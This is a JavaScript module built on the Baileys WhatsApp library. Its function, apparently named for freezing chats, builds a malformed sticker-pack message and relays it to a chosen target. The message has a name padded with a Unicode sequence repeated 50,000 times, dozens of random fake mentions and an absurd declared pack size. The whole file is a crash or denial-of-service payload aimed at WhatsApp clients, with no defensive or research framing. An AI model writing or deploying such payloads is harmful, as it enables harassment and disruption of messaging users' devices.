'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const { proto } = require('@whiskeysockets/baileys');
const crypto = require('crypto');

async function chatFrezz0e(foxspam, target) {
    try {
        for (let s = 0; s < 1; s++) {
            const stickerMessage = generateWAMessageFromContent(
                target,
                proto.Message.fromObject({
                    botInvokeMessage: {
                        message: {
                            messageContextInfo: {
                                messageSecret: crypto.randomBytes(32),
                                deviceListMetadata: {
                                    senderKeyIndex: 0,
                                    senderTimestamp: Date.now(),
                                    recipientKeyIndex: 0
                                }
                            },
                            stickerPackMessage: {
                                stickerPackId: "1e66102f-2c7c-4bb9-80cf-811e922bd1a8",
                                name: "XinvasionX" + "𑇂𑆵𑆴𑆿".repeat(50000),
                                publisher: "t.me/johnleosm1th",
                                stickers: [
                                    {
                                        fileName: "aZx-55hzR-QpFJE0CLazii3xvH1jwAE5owBJ9Q+1weg=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "dF9xmRe414rAWSrBRaYer7wahovMEwlPRVJFzVDUGIw=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "kmgU36CKofP+dXww1B7TVvTtQLK9CEuWbPYd9ABRtAw=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "XZz6gF1lXcyGRjz1k6nrv2xW8y2L9MofMpsmlFZIMgY=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "iYjIgEp2J/4bF2jDJiEThzU5uNVd3ArB4eXmmr8JG5M=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "wLfOdZJ3/jE8EdS+rQDNpjMn9i+jrsCPc3DnfrpbEao=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "B4aUTYO1xHj2VwCeNgFkchqtD5lZ/59omLb5bi5NvOw=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "lsS7uO7IqZJ8PQSoDYDzx0ZCyF+e6hTMEobkt1f8eA0=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "A2PvEWo9tBZupS1V1YXKJ5iwfSRdrwlmceNdy4UksR8=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    },
                                    {
                                        fileName: "HDV3jx/hSV5OJ+bLx36+dnZ+Br4Mkr8X5KqRL0aI2Xo=.webp",
                                        isAnimated: false,
                                        emojis: [""],
                                        accessibilityLabel: "",
                                        isLottie: false,
                                        mimetype: "image/webp"
                                    }
                                ],
                                fileLength: "8020935",
                                fileSha256: "77oJbl0eWZ4bi8z0RZxLsZJ1tu+f/ZErcYE8Sj2K1+U=",
                                fileEncSha256: "2KwixOJtpl4ivq8HMgTQGICW+HMxLnZuQmUN6KPD4kg=",
                                mediaKey: "i4I6325nsuHeYhj4KuyeZ+8bHAxE6A5Rt5uzyNRIaTk=",
                                directPath: "/v/t62.15575-24/23212937_564001070100700_5740166209540264226_n.enc",
                                contextInfo: { 
                                    mentionedJid: [
                                        "0@s.whatsapp.net",
                                        ...Array.from({ length: 50 }, () =>
                                            `1${Math.floor(Math.random() * 5000000)}@s.whatsapp.net`
                                        )
                                    ]
                                },
                                packDescription: "",
                                mediaKeyTimestamp: "1749506440",
                                trayIconFileName: "1e66102f-2c7c-4bb9-80cf-811e922bd1a8.png",
                                thumbnailHeight: 252,
                                thumbnailWidth: 252,
                                stickerPackSize: "15000000000",
                                stickerPackOrigin: "USER_CREATED"
                            }
                        }
                    }
                }),
                { userJid: target }
            );

            await foxspam.relayMessage(target, stickerMessage.message, { 
                messageId: stickerMessage.key.id,
                participant: { jid: target }
            });
            await sleep(100);
        }
    } catch (e) {
        console.error(e);
    }
}

module.exports = { chatFrezz0e: chatFrezz0e };
